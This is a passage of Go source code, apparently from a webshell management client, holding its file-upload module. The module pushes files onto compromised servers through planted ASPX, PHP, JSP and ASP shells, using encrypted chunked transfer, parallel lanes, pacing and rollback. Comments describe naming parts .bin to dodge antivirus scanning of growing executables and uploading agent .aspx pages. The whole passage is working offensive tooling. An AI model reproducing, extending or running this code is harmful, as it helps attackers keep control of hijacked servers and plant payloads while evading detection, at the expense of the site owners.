// 固定 256KB 涓流分块（保护站点优先；大块被代理/容器拒绝时仍会自动降到更小块）。
func (s *Service) uploadRawCS(ctx context.Context, card *model.Card, path string, data []byte, overwrite bool, progress ProgressFunc) OpResult {
	p := sanitizePath(normPath(path), langOf(card))
	total := len(data)
	if !overwrite {
		if exists, _ := s.Exists(ctx, card, path); exists {
			return failResult("文件已存在，如需覆盖请选择覆盖模式", "EXISTS")
		}
	}
	if total == 0 {
		// 空文件：一帧 W 模式即可创建（壳写 0 字节并回 OK\t0）。
		out, err := s.rawWrite(ctx, card, buildRawUploadPayload(p, 'W', nil), TimeoutUpload)
		if err != nil {
			return failResult("上传失败: "+explainUploadFailure(p, err.Error()), "")
		}
		if !rawWriteOK(out) {
			return failResult("上传失败: 目标返回: "+clip(out, 200), "")
		}
		return okResult("文件上传成功")
	}
	// 大文件且壳支持多会话、且显式放开多路时，才并行上传部件再合并。
	if uploadWorkers() > 1 && s.multiSess != nil && total >= 4*rawChunkMax && s.multiSess(ctx, card) {
		return s.uploadRawParallelCS(ctx, card, path, data, overwrite, progress)
	}

	if progress != nil {
		progress(Progress{Total: int64(total)})
	}
	done := int64(0)
	chunk := rawProbeChunk
	ceiling := rawChunkMax
	chunkNo := 0
	// 最后一帧回执带 OK\t<size> 并比对通过时，最终大小已证明，免校验包。
	lastChunkSizeOK := false
	tuner, paced := newPaceTuner()
	for i := 0; i < total; {
		if cerr := ctx.Err(); cerr != nil {
			s.rawRollback(ctx, card, path, nil)
			return failResult(fmt.Sprintf("上传已取消: %v", cerr), DetailCanceled)
		}
		end := i + chunk
		if end > total {
			end = total
		}
		mode := byte('A')
		if i == 0 {
			mode = 'W'
		}
		chunkNo++
		t0 := time.Now()
		out, err := s.rawWrite(ctx, card, buildRawUploadPayload(p, mode, data[i:end]), TimeoutUpload)
		expect := done + int64(end-i)
		lastChunkSizeOK = false
		if err == nil {
			if got, ok := parseRawOKSize(out); ok {
				if got != expect {
					s.rawRollback(ctx, card, path, nil)
					return failResult(fmt.Sprintf("第 %d 块大小不一致：期望 %d，目标返回 %d", chunkNo, expect, got), "SIZE_MISMATCH")
				}
				lastChunkSizeOK = true
			} else if !rawWriteOK(out) {
				err = fmt.Errorf("目标返回: %s", clip(out, 200))
			}
		}
		if err != nil {
			if chunk > rawProbeChunk {
				next := chunk / 2
				if next < rawProbeChunk {
					next = rawProbeChunk
				}
				slog.Warn("fileops: U1 大块被拒，降块重试", "card", card.Name,
					"path", p, "from", chunk, "to", next, "err", clip(err.Error(), 200))
				chunk = next
				ceiling = next
				continue
			}
			s.rawRollback(ctx, card, path, nil)
			return failResult("上传失败: "+explainUploadFailure(p, err.Error()), "")
		}
		done = expect
		i = end
		if progress != nil {
			progress(Progress{Done: done, Total: int64(total)})
		}
		chunk = adaptUploadChunkWith(chunk, ceiling, time.Since(t0), rawFastChunk, rawSlowChunk, rawProbeChunk)
		if chunk < rawProbeChunk {
			chunk = rawProbeChunk
		}
		if paced && i < total {
			if !sleepCtx(ctx, tuner.next(time.Since(t0))) {
				s.rawRollback(ctx, card, path, nil)
				return failResult(fmt.Sprintf("上传已取消: %v", ctx.Err()), DetailCanceled)
			}
		}
	}
	if progress != nil {
		progress(Progress{Done: done, Total: int64(total), Stage: StageVerify})
	}
	if !lastChunkSizeOK {
		if err := s.verifyUploadSize(ctx, card, path, int64(total)); err != nil {
			s.rawRollback(ctx, card, path, nil)
			return failResult(err.Error(), "SIZE_MISMATCH")
		}
	}
	return okResult("文件上传成功")
}

// uploadRawParallelCS 用最多 4 条 lane 并行上传部件（<path>.pNN），再用一条 C# 命令
// 按序合并并删除部件。每块仍是 U1 原生帧，不走 C# 编译。
// 默认只开 1 路（uploadWorkers），只有显式设置 ASPARTAME_UPLOAD_WORKERS>1 才并行。
func (s *Service) uploadRawParallelCS(ctx context.Context, card *model.Card, path string, data []byte, overwrite bool, progress ProgressFunc) OpResult {
	p := sanitizePath(normPath(path), langOf(card))
	total := len(data)
	workers := uploadWorkers()
	if workers < 1 {
		workers = 1
	}
	if workers > 4 {
		workers = 4
	}
	per := (total + workers - 1) / workers
	nWorkers := (total + per - 1) / per
	if nWorkers < 1 {
		nWorkers = 1
	}
	partPath := func(i int) string { return fmt.Sprintf("%s.p%02d", p, i) }
	parts := make([]string, 0, nWorkers)
	for i := 0; i < nWorkers; i++ {
		parts = append(parts, partPath(i))
	}
	cleanup := func() { s.rawRollback(ctx, card, path, parts) }

	slog.Info("fileops: U1 并行上传", "card", card.Name, "path", path,
		"bytes", total, "workers", nWorkers, "rangeBytes", per)

	var (
		wg       sync.WaitGroup
		mu       sync.Mutex
		pMu      sync.Mutex
		firstErr error
		done     int64
	)
	report := func(cur int64) {
		if progress == nil {
			return
		}
		pMu.Lock()
		progress(Progress{Done: cur, Total: int64(total)})
		pMu.Unlock()
	}
	cctx, cancel := context.WithCancel(ctx)
	defer cancel()

	for i := 0; i < nWorkers; i++ {
		start := i * per
		end := start + per
		if start >= total {
			break
		}
		if end > total {
			end = total
		}
		wg.Add(1)
		go func(i, start, end int) {
			defer wg.Done()
			wctx := shell.WithLane(cctx, i+1) // lane 0 留给普通命令/合并
			pp := partPath(i)
			chunk := rawProbeChunk
			ceiling := rawChunkMax
			tuner, paced := newPaceTuner()
			off := start
			for off < end {
				if cerr := cctx.Err(); cerr != nil {
					mu.Lock()
					if firstErr == nil {
						firstErr = cerr
					}
					mu.Unlock()
					return
				}
				n := chunk
				if end-off < n {
					n = end - off
				}
				mode := byte('A')
				if off == start {
					mode = 'W'
				}
				t0 := time.Now()
				out, err := s.rawWrite(wctx, card, buildRawUploadPayload(pp, mode, data[off:off+n]), TimeoutUpload)
				expect := int64(off-start) + int64(n)
				if err == nil {
					if got, ok := parseRawOKSize(out); ok {
						if got != expect {
							err = fmt.Errorf("部件大小不一致：期望 %d，目标返回 %d", expect, got)
						}
					} else if !rawWriteOK(out) {
						err = fmt.Errorf("目标返回: %s", clip(out, 200))
					}
				}
				if err != nil {
					if chunk > rawProbeChunk {
						next := chunk / 2
						if next < rawProbeChunk {
							next = rawProbeChunk
						}
						chunk = next
						ceiling = next
						continue
					}
					mu.Lock()
					if firstErr == nil {
						firstErr = err
					}
					mu.Unlock()
					cancel()
					return
				}
				off += n
				report(atomic.AddInt64(&done, int64(n)))
				chunk = adaptUploadChunkWith(chunk, ceiling, time.Since(t0), rawFastChunk, rawSlowChunk, rawProbeChunk)
				if chunk < rawProbeChunk {
					chunk = rawProbeChunk
				}
				if paced && off < end {
					if !sleepCtx(cctx, tuner.next(time.Since(t0))) {
						return
					}
				}
			}
		}(i, start, end)
	}
	wg.Wait()
	if err := firstErr; err != nil {
		cleanup()
		if ctx.Err() != nil {
			return failResult(fmt.Sprintf("上传已取消: %v", ctx.Err()), DetailCanceled)
		}
		return failResult("上传失败: "+explainUploadFailure(p, err.Error()), "")
	}

	if progress != nil {
		pMu.Lock()
		progress(Progress{Done: done, Total: int64(total), Stage: StageMerge})
		pMu.Unlock()
	}
	// 合并复用 1 号 lane：worker 已全部结束，不需要额外为 lane 0 再做一次握手。
	mergeCtx := shell.WithLane(ctx, 1)
	op, detail, err := s.execOp(mergeCtx, card, csgen.MergeParts(csDialectOf(card), p, parts), TimeoutUpload)
	if err != nil || !op.OK() {
		cleanup()
		msg := opDetail(op.Detail, detail)
		if err != nil {
			msg = err.Error()
		}
		return failResult("上传失败: 合并分块 "+explainUploadFailure(p, msg), detail)
	}
	if got, ok := parseOpSize(detail); ok {
		if got != int64(total) {
			cleanup()
			return failResult(fmt.Sprintf("上传后大小不一致：本地 %d 字节，目标 %d 字节", total, got), "SIZE_MISMATCH")
		}
		return okResult("文件上传成功")
	}
	if err := s.verifyUploadSize(ctx, card, path, int64(total)); err != nil {
		cleanup()
		return failResult(err.Error(), "SIZE_MISMATCH")
	}
	return okResult("文件上传成功")
}

// buildBulkRegPayload 组装注册 payload：'U',mode + token(32 ASCII) + encKey(32) +
// macKey(32) [+ total(8,BE) 仅 U4] + path(UTF-8) + 0x00。
// U4 带上总大小，壳端可把文件置为稀疏并按总长 SetLength 预分配——
// 否则 NTFS 会在随机偏移写扩展文件时同步把空洞清零（累计可达整文件大小）。
func buildBulkRegPayload(mode byte, token string, encKey, macKey []byte, total int64, path string) []byte {
	buf := make([]byte, 0, 10+len(token)+len(encKey)+len(macKey)+len(path)+1)
	buf = append(buf, 'U', mode)
	buf = append(buf, token...)
	buf = append(buf, encKey...)
	buf = append(buf, macKey...)
	if mode == '4' {
		var l [8]byte
		binary.BigEndian.PutUint64(l[:], uint64(total))
		buf = append(buf, l[:]...)
	}
	buf = append(buf, path...)
	buf = append(buf, 0)
	return buf
}

// buildBulkCSBody 组装 U2 分块 body：IV(16) + plainLen(4, BE) + AES-CBC密文(PKCS7) + HMAC-SHA256。
// HMAC 覆盖 IV+长度+密文；壳端用 .NET 原生 AES-CBC/HMAC 校验解密后追加落盘。
func buildBulkCSBody(encKey, macKey, plain []byte) ([]byte, error) {
	iv := make([]byte, 16)
	if _, err := rand.Read(iv); err != nil {
		return nil, err
	}
	block, err := aes.NewCipher(encKey)
	if err != nil {
		return nil, err
	}
	pad := 16 - len(plain)%16
	pt := make([]byte, len(plain)+pad)
	copy(pt, plain)
	for i := len(plain); i < len(pt); i++ {
		pt[i] = byte(pad)
	}
	ct := make([]byte, len(pt))
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(ct, pt)

	body := make([]byte, 0, 20+len(ct)+32)
	body = append(body, iv...)
	var l [4]byte
	binary.BigEndian.PutUint32(l[:], uint32(len(plain)))
	body = append(body, l[:]...)
	body = append(body, ct...)
	mac := hmac.New(sha256.New, macKey)
	mac.Write(body)
	return append(body, mac.Sum(nil)...), nil
}

// ---- PHP/JSP 原生 bulk 上传（单 token 顺序追加）----
//
// 与 ASPX U2 同一线上格式：注册帧 'U2'+token+encKey+macKey+path+0 经隧道命令面下发
// （壳在执行 payload 前按前缀拦截注册），分块以原始 AES-CBC+HMAC 密文 POST
// （?u=<token>&o=<offset>，body ≈ 明文+52B），最后 'U3' 收尾帧关流并回最终大小。
// 目标壳不支持时注册会被拒绝：记入 bulkOff 短路（进程内一次），调用方回退常规分块。

func (s *Service) bulkUnsupported(card *model.Card) bool {
	if card == nil {
		return false
	}
	s.bulkMu.Lock()
	defer s.bulkMu.Unlock()
	return s.bulkOff[cardCachePrefix(card)]
}

func (s *Service) markBulkUnsupported(card *model.Card) {
	if card == nil {
		return
	}
	s.bulkMu.Lock()
	defer s.bulkMu.Unlock()
	if s.bulkOff == nil {
		s.bulkOff = map[string]bool{}
	}
	s.bulkOff[cardCachePrefix(card)] = true
}

// bulkNativeCap 报告该卡片是否值得尝试原生 bulk（PHP/JSP）：
// ECDH 看 aspdbg 诊断，MAGIC 乐观尝试（注册被拒后自动短路）。
func (s *Service) bulkNativeCap(ctx context.Context, card *model.Card) bool {
	if s.bulkRegister == nil || s.rawBulkPost == nil || s.rawBulkCap == nil {
		return false
	}
	lang := langOf(card)
	if lang != "PHP" && lang != "JSP" {
		return false
	}
	if s.bulkUnsupported(card) {
		return false
	}
	return s.rawBulkCap(ctx, card)
}

// uploadBulkNative 用原生 bulk 通道顺序上传单个文件（失败由调用方回退常规分块）。
// 注册成功即截断目标文件；任何后续失败都删除残文件再返回，保证回退路径从干净状态开始。
func (s *Service) uploadBulkNative(ctx context.Context, card *model.Card, path string, data []byte, overwrite bool, progress ProgressFunc) OpResult {
	rawP := normPath(path)
	total := len(data)
	if !overwrite {
		if exists, _ := s.Exists(ctx, card, path); exists {
			return failResult("文件已存在，如需覆盖请选择覆盖模式", "EXISTS")
		}
	}

	tokenB := make([]byte, 16)
	enc := make([]byte, 32)
	mac := make([]byte, 32)
	for _, b := range [][]byte{tokenB, enc, mac} {
		if _, err := rand.Read(b); err != nil {
			return failResult("上传失败: "+err.Error(), "")
		}
	}
	token := hex.EncodeToString(tokenB)

	rollback := func() {
		rctx, cancel := context.WithTimeout(context.WithoutCancel(ctx), 30*time.Second)
		defer cancel()
		s.deleteQuiet(rctx, card, rawP, false)
	}
	closeQuiet := func() {
		if s.bulkClose == nil {
			return
		}
		cctx2, cancel2 := context.WithTimeout(context.WithoutCancel(ctx), 20*time.Second)
		defer cancel2()
		if out, err := s.bulkClose(cctx2, card, token, TimeoutDefault); err != nil {
			slog.Warn("fileops: bulk 关流失败（不影响文件本身）", "err", clip(err.Error(), 160))
		} else if sz, ok := parseRawOKSize(out); ok && sz != int64(total) {
			slog.Warn("fileops: bulk 关流回执大小与期望不一致", "got", sz, "want", total)
		}
	}

	// 注册：壳端截断目标文件并登记 token 状态。此帧被明确拒绝（旧壳）时短路缓存。
	out, err := s.bulkRegister(ctx, card, buildBulkRegPayload('2', token, enc, mac, 0, rawP), TimeoutUpload)
	if err != nil || !rawWriteOK(out) {
		msg := out
		if err != nil {
			msg = err.Error()
		}
		if err == nil {
			// 壳已响应但不认注册帧：探明不支持，本进程内不再浪费注册包。
			s.markBulkUnsupported(card)
			rollback()
		}
		return failResult("上传失败: "+explainUploadFailure(rawP, clip(msg, 200)), "")
	}

	if progress != nil {
		progress(Progress{Total: int64(total)})
	}
	slog.Info("fileops: 原生 bulk 上传", "card", card.Name, "path", rawP, "bytes", total, "lang", langOf(card))

	tuner, paced := newPaceTuner()
	chunk := bulkCSProbe
	ceiling := bulkCSChunk
	fail := func(msg string) OpResult {
		closeQuiet()
		rollback()
		return failResult("上传失败: "+explainUploadFailure(rawP, msg), "")
	}
	for off := 0; ; {
		n := chunk
		if total-off < n {
			n = total - off
		}
		if n < 0 {
			n = 0
		}
		body, berr := buildBulkCSBody(enc, mac, data[off:off+n])
		if berr != nil {
			return fail(berr.Error())
		}
		t0 := time.Now()
		applied, serr := s.sendBulkChunk(ctx, card, token, int64(off), body, int64(n), false)
		if serr != nil || !applied {
			if cerr := ctx.Err(); cerr != nil {
				return fail(fmt.Sprintf("上传已取消: %v", cerr))
			}
			msg := "分块写入未确认"
			if serr != nil {
				msg = serr.Error()
			}
			return fail(msg)
		}
		off += n
		cost := time.Since(t0)
		if progress != nil {
			progress(Progress{Done: int64(off), Total: int64(total)})
		}
		if total == 0 || off >= total {
			break
		}
		chunk = adaptUploadChunkWith(chunk, ceiling, cost, rawFastChunk, rawSlowChunk, bulkCSProbe)
		if chunk < bulkCSProbe {
			chunk = bulkCSProbe
		}
		if paced {
			if !sleepCtx(ctx, tuner.next(cost)) {
				return fail(fmt.Sprintf("上传已取消: %v", ctx.Err()))
			}
		}
		if ctx.Err() != nil {
			return fail(fmt.Sprintf("上传已取消: %v", ctx.Err()))
		}
	}
	closeQuiet()
	// 单 token 顺序写：sendBulkChunk 已逐块按 OK\t<偏移+长度> 精确比对，无需再验大小。
	return okResult("文件上传成功")
}

// uploadBulkCS 用 U2 原生分块通道上传（壳需报告 UPLOAD=raw2）。
// 默认单路涓流；只有显式放开 ASPARTAME_UPLOAD_WORKERS>1 时才按 4/8 路并行部件上传，
// 最后一条 C# 命令合并。
func (s *Service) uploadBulkCS(ctx context.Context, card *model.Card, path string, data []byte, overwrite bool, progress ProgressFunc) OpResult {
	rawP := normPath(path)
	total := len(data)
	if !overwrite {
		if exists, _ := s.Exists(ctx, card, path); exists {
			return failResult("文件已存在，如需覆盖请选择覆盖模式", "EXISTS")
		}
	}

	maxLanes := uploadWorkers()
	if maxLanes < 1 {
		maxLanes = 1
	}
	// 涓流模式（默认单路）只用一个 token 顺序追加，零额外状态；
	// 只有显式放开多路（ASPARTAME_UPLOAD_WORKERS>1）才切分区件并行。
	partsN := 1
	if maxLanes > 1 {
		switch {
		case total >= 32<<20:
			partsN = 8
		case total >= 4<<20:
			partsN = 4
		}
		if maxLanes > partsN {
			maxLanes = partsN
		}
	}

	// U3 直写：多 lane 直接写同一个文件的不同区间，省掉"部件 + 合并"的 3 倍磁盘 IO。
	// 目标磁盘慢（实测 ~11MB/s）时合并本身就要 ~40s，这一项收益最大。
	randomMode := partsN > 1 && s.rawBulk4Cap != nil && s.rawBulk4Cap(ctx, card)
	regMode := byte('2')
	if randomMode {
		regMode = '4'
	}
	slog.Info("fileops: U2 原生上传", "card", card.Name, "path", rawP,
		"bytes", total, "parts", partsN, "lanes", maxLanes, "chunk", bulkCSChunk, "direct", randomMode,
		"paceMs", uploadPace().Milliseconds())

	partPath := func(i int) string {
		if partsN == 1 || randomMode {
			return rawP // U3：所有 lane 直写最终文件的不同区间
		}
		// .bin 后缀：避开杀毒软件对“增长中的 .exe”做实时扫描。
		return fmt.Sprintf("%s.p%02d.bin", rawP, i)
	}

	type bulkPart struct {
		mu             sync.Mutex
		token          string
		enc, mac       []byte
		path           string
		start, end     int
		partOff        int64
		chunk, ceiling int
		done           bool
	}
	register := func(p *bulkPart) error {
		tb := make([]byte, 16)
		enc := make([]byte, 32)
		mac := make([]byte, 32)
		for _, b := range [][]byte{tb, enc, mac} {
			if _, err := rand.Read(b); err != nil {
				return err
			}
		}
		token := hex.EncodeToString(tb)
		out, err := s.rawWrite(ctx, card, buildBulkRegPayload(regMode, token, enc, mac, int64(total), p.path), TimeoutUpload)
		if err != nil {
			return err
		}
		if !rawWriteOK(out) {
			return fmt.Errorf("原生上传通道注册失败: %s", clip(out, 200))
		}
		p.token, p.enc, p.mac = token, enc, mac
		return nil
	}

	parts := make([]*bulkPart, 0, partsN)
	partPaths := make([]string, 0, partsN)
	if randomMode {
		// U3 直接写最终文件：先删掉旧文件，避免旧尾巴导致大小校验失败。
		s.deleteQuiet(ctx, card, rawP, false)
	}
	for i := 0; i < partsN; i++ {
		start := i * total / partsN
		end := (i + 1) * total / partsN
		p := &bulkPart{path: partPath(i), start: start, end: end,
			chunk: bulkCSProbe, ceiling: bulkCSChunk}
		if end-start < p.chunk {
			p.chunk = end - start
			if p.chunk <= 0 {
				p.chunk = bulkCSProbe
			}
		}
		if err := register(p); err != nil {
			s.rawRollback(ctx, card, rawP, partPaths)
			return failResult("上传失败: "+explainUploadFailure(rawP, err.Error()), "")
		}
		parts = append(parts, p)
		partPaths = append(partPaths, p.path)
	}
	cleanup := func() { s.rawRollback(ctx, card, rawP, partPaths) }

	// 上传完成后立即关闭壳端文件流（U3 收尾帧）：否则目标 ASP.NET 编译刚上传的
	// 页面（agent/.aspx）会报“文件正由另一进程使用”。清理路径也尽力关闭。
	closeStreams := func() {
		if s.bulkClose == nil || s.bulkCloseCap == nil || !s.bulkCloseCap(ctx, card) {
			return
		}
		cctx2, cancel2 := context.WithTimeout(context.WithoutCancel(ctx), 20*time.Second)
		defer cancel2()
		for _, p := range parts {
			if _, err := s.bulkClose(cctx2, card, p.token, TimeoutDefault); err != nil {
				slog.Warn("fileops: 关闭上传流失败（不影响文件本身）", "part", p.path, "err", clip(err.Error(), 160))
			}
		}
	}

	if total == 0 {
		// 空文件：一帧空明文即可创建（PKCS7 后密文 16 字节，壳端写 0 字节）。
		body, err := buildBulkCSBody(parts[0].enc, parts[0].mac, nil)
		if err == nil {
			var out string
			out, err = s.rawBulkPost(ctx, card, parts[0].token, 0, body, TimeoutUpload)
			if err == nil && !rawWriteOK(out) {
				err = fmt.Errorf("目标返回: %s", clip(out, 200))
			}
		}
		if err != nil {
			cleanup()
			return failResult("上传失败: "+explainUploadFailure(rawP, err.Error()), "")
		}
		return okResult("文件上传成功")
	}

	var (
		wg        sync.WaitGroup
		mu        sync.Mutex
		pMu       sync.Mutex
		firstErr  error
		done      int64
		partsDone int32
	)
	report := func(cur int64) {
		if progress == nil {
			return
		}
		pMu.Lock()
		progress(Progress{Done: cur, Total: int64(total)})
		pMu.Unlock()
	}
	cctx, cancel := context.WithCancel(ctx)
	defer cancel()
	setErr := func(err error) {
		mu.Lock()
		if firstErr == nil {
			firstErr = err
		}
		mu.Unlock()
		cancel()
	}

	for w := 0; w < maxLanes; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			tuner, paced := newPaceTuner()
			for {
				if cctx.Err() != nil || atomic.LoadInt32(&partsDone) >= int32(partsN) {
					return
				}

				// 抢一个未完成的部件（TryLock 失败说明别的 lane 正在用它）。
				var p *bulkPart
				for _, cand := range parts {
					if cand.mu.TryLock() {
						if cand.done {
							cand.mu.Unlock()
							continue
						}
						p = cand
						break
					}
				}
				if p == nil {
					time.Sleep(20 * time.Millisecond)
					continue
				}

				n := p.chunk
				if rest := p.end - p.start - int(p.partOff); rest < n {
					n = rest
				}
				if n <= 0 {
					p.done = true
					p.mu.Unlock()
					atomic.AddInt32(&partsDone, 1)
					continue
				}
				off := p.start + int(p.partOff)
				postOff := p.partOff
				if randomMode {
					postOff = int64(p.start) + p.partOff
				}
				t0 := time.Now()
				body, err := buildBulkCSBody(p.enc, p.mac, data[off:off+n])
				applied := false
				if err == nil {
					applied, err = s.sendBulkChunk(cctx, card, p.token, postOff, body, int64(n), randomMode)
				}
				if err != nil {
					if errors.Is(err, errBulkResync) {
						// 令牌丢失/长度异常：重注册（Size 归零，下一次写会截断重建）后重传该部件。
						slog.Warn("fileops: U2 分块状态失步，重注册后重传部件", "card", card.Name,
							"part", p.path, "err", clip(err.Error(), 200))
						if rerr := register(p); rerr != nil {
							p.mu.Unlock()
							setErr(rerr)
							return
						}
						if p.partOff > 0 {
							report(atomic.AddInt64(&done, -p.partOff))
						}
						p.partOff = 0
						p.mu.Unlock()
						continue
					}
					if p.chunk > bulkCSProbe {
						// 连接被重置/目标过载时不要原样重发大块（只会加深拥塞），先把块减半再重试。
						next := p.chunk / 2
						if next < bulkCSProbe {
							next = bulkCSProbe
						}
						slog.Warn("fileops: U2 分块失败，降块重试", "part", p.path,
							"from", p.chunk, "to", next, "err", clip(err.Error(), 200))
						p.chunk = next
						p.ceiling = next
						p.mu.Unlock()
						continue
					}
					p.mu.Unlock()
					setErr(err)
					return
				}
				if !applied {
					p.mu.Unlock()
					setErr(fmt.Errorf("分块写入未确认（%s）", p.path))
					return
				}
				p.partOff += int64(n)
				cost := time.Since(t0)
				if p.partOff >= int64(p.end-p.start) {
					p.done = true
					atomic.AddInt32(&partsDone, 1)
				}
				p.chunk = adaptUploadChunkWith(p.chunk, p.ceiling, cost, rawFastChunk, rawSlowChunk, bulkCSProbe)
				if p.chunk < bulkCSProbe {
					p.chunk = bulkCSProbe
				}
				p.mu.Unlock()

				report(atomic.AddInt64(&done, int64(n)))
				var pause time.Duration
				if paced {
					pause = tuner.next(cost)
				}
				slog.Debug("fileops: U2 分块完成", "part", p.path, "bytes", n,
					"cost", cost.Round(time.Millisecond), "paceMs", pause.Milliseconds())
				if cost > 5*time.Second {
					slog.Warn("fileops: 目标写盘迟滞，已自动放慢上传以保护站点",
						"cost", cost.Round(time.Millisecond), "paceMs", pause.Milliseconds())
				}
				if pause > 0 {
					select {
					case <-cctx.Done():
						return
					case <-time.After(pause):
					}
				}

			}
		}()
	}
	wg.Wait()
	if err := firstErr; err != nil {
		closeStreams()
		cleanup()
		if ctx.Err() != nil {
			return failResult(fmt.Sprintf("上传已取消: %v", ctx.Err()), DetailCanceled)
		}
		return failResult("上传失败: "+explainUploadFailure(rawP, err.Error()), "")
	}
	closeStreams()

	if partsN == 1 || randomMode {
		if progress != nil {
			pMu.Lock()
			progress(Progress{Done: done, Total: int64(total), Stage: StageVerify})
			pMu.Unlock()
		}
		// 单部件顺序写：sendBulkChunk 已逐块按 OK\t<偏移+长度> 精确比对，
		// 全部通过即证明最终大小正确，不再多发一个校验包。
		// U4 随机直写模式回执是整文件长度（注册时已 SetLength(total)），
		// 不能证明内容写全，仍补一次目标端大小复核。
		if partsN == 1 {
			return okResult("文件上传成功")
		}
		if err := s.verifyUploadSize(ctx, card, path, int64(total)); err != nil {
			cleanup()
			return failResult(err.Error(), "SIZE_MISMATCH")
		}
		return okResult("文件上传成功")
	}

	if progress != nil {
		pMu.Lock()
		progress(Progress{Done: done, Total: int64(total), Stage: StageMerge})
		pMu.Unlock()
	}
	op, detail, err := s.execOp(ctx, card, csgen.MergeParts(csDialectOf(card), sanitizePath(rawP, langOf(card)), partPaths), TimeoutUpload)
	if err != nil || !op.OK() {
		cleanup()
		msg := opDetail(op.Detail, detail)
		if err != nil {
			msg = err.Error()
		}
		return failResult("上传失败: 合并分块 "+explainUploadFailure(rawP, msg), detail)
	}
	if got, ok := parseOpSize(detail); ok {
		if got != int64(total) {
			cleanup()
			return failResult(fmt.Sprintf("上传后大小不一致：本地 %d 字节，目标 %d 字节", total, got), "SIZE_MISMATCH")
		}
		return okResult("文件上传成功")
	}
	if err := s.verifyUploadSize(ctx, card, path, int64(total)); err != nil {
		cleanup()
		return failResult(err.Error(), "SIZE_MISMATCH")
	}
	return okResult("文件上传成功")
}

func parseCertutilHash(body string) (string, bool) {
	for _, line := range strings.Split(body, "\n") {
		s := strings.ToLower(strings.ReplaceAll(strings.TrimSpace(line), " ", ""))
		if len(s) != 64 {
			continue
		}
		ok := true
		for i := 0; i < len(s); i++ {
			c := s[i]
			if !((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f')) {
				ok = false
				break
			}
		}
		if ok {
			return s, true
		}
	}
	return "", false
}

func isASCIIPath(p string) bool {
	for i := 0; i < len(p); i++ {
		if p[i] >= 0x80 {
			return false
		}
	}
	return true
}

// uploadBulkASP 使用新 ASP 壳的原生 bulk 通道：
//  1. U0 注册：token + 随机 AES/HMAC key + 目标路径（走加密 ECDH 命令）；
//  2. 每个 192KB 分块：AES-256-CBC，普通 form POST 到 ?ub=<token>&w=<worker>；
//  3. 壳侧原生 .NET AES 解密 -> ADODB 写入 <dir>/.u<token>_w<worker>.bin；
//  4. U8 壳内 ADODB 合并（cmd 读不到 IUSR 写出的分块）+ 大小/SHA-256 校验，
//     删除分块并注销 token。
//
// 分块 POST 不占用 ECDH 会话，路径/密钥不进 URL；流量为 AES-CBC 密文。
func (s *Service) uploadBulkASP(ctx context.Context, card *model.Card, path string, data []byte, progress ProgressFunc) OpResult {
	lang := langOf(card)
	p := sanitizePath(normPath(path), lang)
	total := len(data)
	if total == 0 {
		return failResult("上传失败: 空文件", "")
	}
	if s.bulkPost == nil {
		return failResult("上传失败: 原生通道未注入", "")
	}

	tokenB := make([]byte, 16)
	encKey := make([]byte, 32)
	macKey := make([]byte, 32)
	for _, b := range [][]byte{tokenB, encKey, macKey} {
		if _, err := rand.Read(b); err != nil {
			return failResult("上传失败: 随机数生成失败", err.Error())
		}
	}
	token := hex.EncodeToString(tokenB)
	pb := []byte(p)
	if len(pb) == 0 || len(pb) > 1024 {
		return failResult("上传失败: 路径长度非法", "")
	}
	payload := make([]byte, 0, 100+len(pb))
	payload = append(payload, 'U', '0')
	payload = append(payload, token...)
	payload = append(payload, encKey...)
	payload = append(payload, macKey...)
	payload = append(payload, byte(len(pb)>>8), byte(len(pb)))
	payload = append(payload, pb...)
	reg := s.exec(ctx, card, string(payload), TimeoutUpload)
	if reg.Err != nil || strings.TrimSpace(reg.Body) != "OK" {
		msg := strings.TrimSpace(reg.Body)
		if reg.Err != nil {
			msg = reg.Err.Error()
		}
		return failResult("原生上传通道注册失败: "+explainUploadFailure(p, msg), "")
	}

	dir := ""
	if i := strings.LastIndex(p, "/"); i >= 0 {
		dir = p[:i+1]
	}
	base := dir + ".u" + token + "_"
	workers := uploadWorkers()
	if workers < 1 {
		workers = 1
	}
	if workers > 4 {
		workers = 4
	}
	parts := make([]string, workers)
	for i := range parts {
		parts[i] = fmt.Sprintf("%sw%d.bin", base, i)
	}

	deleteParts := func(cctx context.Context) {
		_, _, _ = s.execOp(cctx, card, aspPrelude()+aspDeleteWildcardScript(vbsString(base+"*.bin")), TimeoutDefault)
		s.exec(cctx, card, "U9"+token, TimeoutDefault)
	}
	cleanupAll := func() {
		cctx, cancel := context.WithTimeout(context.WithoutCancel(ctx), 30*time.Second)
		defer cancel()
		s.deleteQuiet(cctx, card, p, false)
		deleteParts(cctx)
	}

	var (
		wg       sync.WaitGroup
		mu       sync.Mutex
		pMu      sync.Mutex
		firstErr error
		done     int64
	)
	cctx, cancel := context.WithCancel(ctx)
	defer cancel()
	report := func(cur int64) {
		if progress == nil {
			return
		}
		pMu.Lock()
		progress(Progress{Done: cur, Total: int64(total)})
		pMu.Unlock()
	}

	failWorker := func(w int, err error) {
		mu.Lock()
		if firstErr == nil {
			firstErr = fmt.Errorf("worker %d: %w", w, err)
		}
		mu.Unlock()
		cancel()
	}

	// 每个 worker 各自处理连续区间，并追加到自己的 part 文件（壳内按 worker 顺序 append）。
	per := (total + workers - 1) / workers
	for w := 0; w < workers; w++ {
		start := w * per
		if start >= total {
			break
		}
		end := start + per
		if end > total {
			end = total
		}
		wg.Add(1)
		go func(w, start, end int) {
			defer wg.Done()
			tuner, paced := newPaceTuner()
			for off := start; off < end; {
				if err := cctx.Err(); err != nil {
					return
				}
				n := bulkASPChunk
				if end-off < n {
					n = end - off
				}
				plain := data[off : off+n]
				t0 := time.Now()
				iv := make([]byte, aes.BlockSize)
				if _, err := rand.Read(iv); err != nil {
					failWorker(w, err)
					return
				}
				block, err := aes.NewCipher(encKey)
				if err != nil {
					failWorker(w, err)
					return
				}
				pad := aes.BlockSize - len(plain)%aes.BlockSize
				buf := make([]byte, len(plain)+pad)
				copy(buf, plain)
				for i := len(plain); i < len(buf); i++ {
					buf[i] = byte(pad)
				}
				ct := make([]byte, len(buf))
				cipher.NewCBCEncrypter(block, iv).CryptBlocks(ct, buf)
				query := map[string]string{
					"ub": token,
					"w":  strconv.Itoa(w),
					"iv": hex.EncodeToString(iv),
				}
				out, err := s.bulkPost(cctx, card, query, ct, "application/octet-stream", TimeoutUpload)
				if err != nil {
					failWorker(w, err)
					return
				}
				if strings.TrimSpace(out) != "OK" {
					failWorker(w, fmt.Errorf("壳返回 %q", clip(out, 80)))
					return
				}
				off += n
